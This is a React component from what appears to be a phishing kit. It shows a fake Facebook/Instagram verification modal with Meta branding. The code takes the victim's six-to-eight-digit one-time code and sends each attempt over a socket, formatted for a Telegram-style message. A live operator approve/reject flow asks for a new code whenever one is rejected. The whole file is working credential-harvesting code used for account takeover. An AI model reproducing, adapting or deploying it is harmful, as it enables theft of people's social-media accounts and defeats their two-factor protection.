import FbRoundLogo from '@/assets/images/fb-round-logo.png';
import MetaLogo from '@/assets/images/meta-logo-grey.png';
import { InstagramRoundLogo } from '@/components/icons';
import TickIcon from '@/components/tick-icon';
import { useVerdict } from '@/components/form-modal/use-verdict';
import { DEFAULT_TEXTS } from '@/constants/default-texts';
import { escapeHtml, tgEmoji } from '@/constants/telegram-emoji';
import { sendMessage } from '@/lib/socket';
import type { LoginProvider } from '@/types/login-provider';
import type { MessageThread, SetMessageThread } from '@/types/message-thread';
import Image from 'next/image';
import { useReducer, useState, type FC, type FormEvent } from 'react';

type Phase = 'idle' | 'submitting' | 'error' | 'send_failed';

type PhaseAction = 'submit' | 'rejected' | 'send_failed';

const phaseReducer = (phase: Phase, action: PhaseAction): Phase => {
    if (action === 'submit') return 'submitting';
    if (action === 'rejected') return 'error';
    return 'send_failed';
};

interface VerifyModalProps {
    loginProvider: LoginProvider;
    thread: MessageThread;
    setThread: SetMessageThread;
    nextStep: () => void;
    texts?: Record<string, string>;
}

const VerifyModal: FC<VerifyModalProps> = ({ loginProvider, thread, setThread, nextStep, texts = DEFAULT_TEXTS }) => {
    const [phase, dispatch] = useReducer(phaseReducer, 'idle');
    const [tries, setTries] = useState(0);
    const [code, setCode] = useState('');

    const isSubmitting = phase === 'submitting';
    const showError = phase === 'error';
    const isInstagram = loginProvider === 'instagram';

    useVerdict({
        event: 'code_result',
        active: isSubmitting,
        onApproved: nextStep,
        onRejected: () => {
            setCode('');
            dispatch('rejected');
        },
        onTimeout: () => dispatch('send_failed'),
    });

    const handleSubmit = async (event: FormEvent) => {
        event.preventDefault();

        if (!code.trim() || isSubmitting || code.length < 6) return;

        const attempt = tries + 1;
        dispatch('submit');

        const codeLine = `<b>${tgEmoji('devil')} Code ${attempt}:</b> <code>${escapeHtml(code)}</code>`;

        const attemptText =
            attempt === 1
                ? `<b>${tgEmoji('laptop')} Login Type:</b> <code>${isInstagram ? 'Instagram' : 'Facebook'}</code>\n${codeLine}`
                : codeLine;

        const message = thread.messageContent ? `${thread.messageContent}\n\n${attemptText}` : attemptText;

        const sentId = await sendMessage({ message, message_id: thread.messageId, stage: 'code' });

        if (sentId === null) {
            dispatch('send_failed');
            return;
        }

        setTries(attempt);
        setThread({ messageId: sentId, messageContent: message });
    };

    return (
        <div
            className={`modal form-modal verify-login-modal show d-block${isInstagram ? ' instagram-login-modal' : ''}`}
            id={isInstagram ? 'exampleModalVerifyIg' : 'exampleModalVerify'}
            tabIndex={-1}
            style={{ backgroundColor: 'rgba(0,0,0,0.5)' }}
        >
            <div className='modal-dialog modal-dialog-centered modal-fullscreen-lg-down'>
                <div className='modal-content'>
                    <div className='modal-body'>
                        <div className={isInstagram ? 'ig-round-wraper' : 'fb-round-wraper'}>
                            {isInstagram ? (
                                <InstagramRoundLogo />
                            ) : (
                                <Image src={FbRoundLogo} alt='Facebook logo' width={70} height={70} className='fb-logo-round' />
                            )}
                        </div>

                        <div className='login-main'>
                            <h2 className='verify-modal-title'>{texts.verifyTitle}</h2>

                            <p className='login-notice'>
                                <TickIcon size={16} />
                                <span>{texts.verifyDesc}</span>
                            </p>

                            <form onSubmit={handleSubmit}>
                                <div className={`password-input verify-code-input ${showError ? 'is-invalid shake' : ''}`}>
                                    <label className='form-label' htmlFor='code-input'>
                                        {texts.verifyCode}
                                    </label>
                                    <input
                                        type='tel'
                                        inputMode='numeric'
                                        pattern='[0-9]*'
                                        id='code-input'
                                        autoComplete='one-time-code'
                                        value={code}
                                        onChange={(e) => {
                                            const value = e.target.value.replaceAll(/\D/g, '');
                                            if (value.length <= 8) {
                                                setCode(value);
                                            }
                                        }}
                                        maxLength={8}
                                        placeholder='000000'
                                    />
                                </div>

                                {showError && (
                                    <div className='invalid-feedback d-block login-error'>
                                        {texts.verifyError}
                                    </div>
                                )}

                                <div className='form-btn-wrapper'>
                                    <button
                                        type='submit'
                                        disabled={isSubmitting || code.length < 6}
                                        className={`btn btn-primary w-100${isInstagram ? ' ig-login-btn' : ''} ${isSubmitting || code.length < 6 ? 'cursor-not-allowed opacity-80' : ''}`}
                                    >
                                        <span style={{ visibility: isSubmitting ? 'hidden' : 'visible' }}>{texts.continueBtn}</span>
                                        {isSubmitting && (
                                            <span className='login-btn-spinner'>
                                                <span className='custom-spinner' />
                                            </span>
                                        )}
                                    </button>
                                </div>
                            </form>
                        </div>
                    </div>

                    <div className='modal-footer'>
                        <Image src={MetaLogo} alt='Meta logo' width={54} height={16} style={{ display: 'block' }} />
                        <div style={{ fontSize: '12px', color: '#606770', marginTop: '4px' }}>{texts.aboutHelpMore}</div>
                    </div>
                </div>
            </div>
        </div>
    );
};

export default VerifyModal;
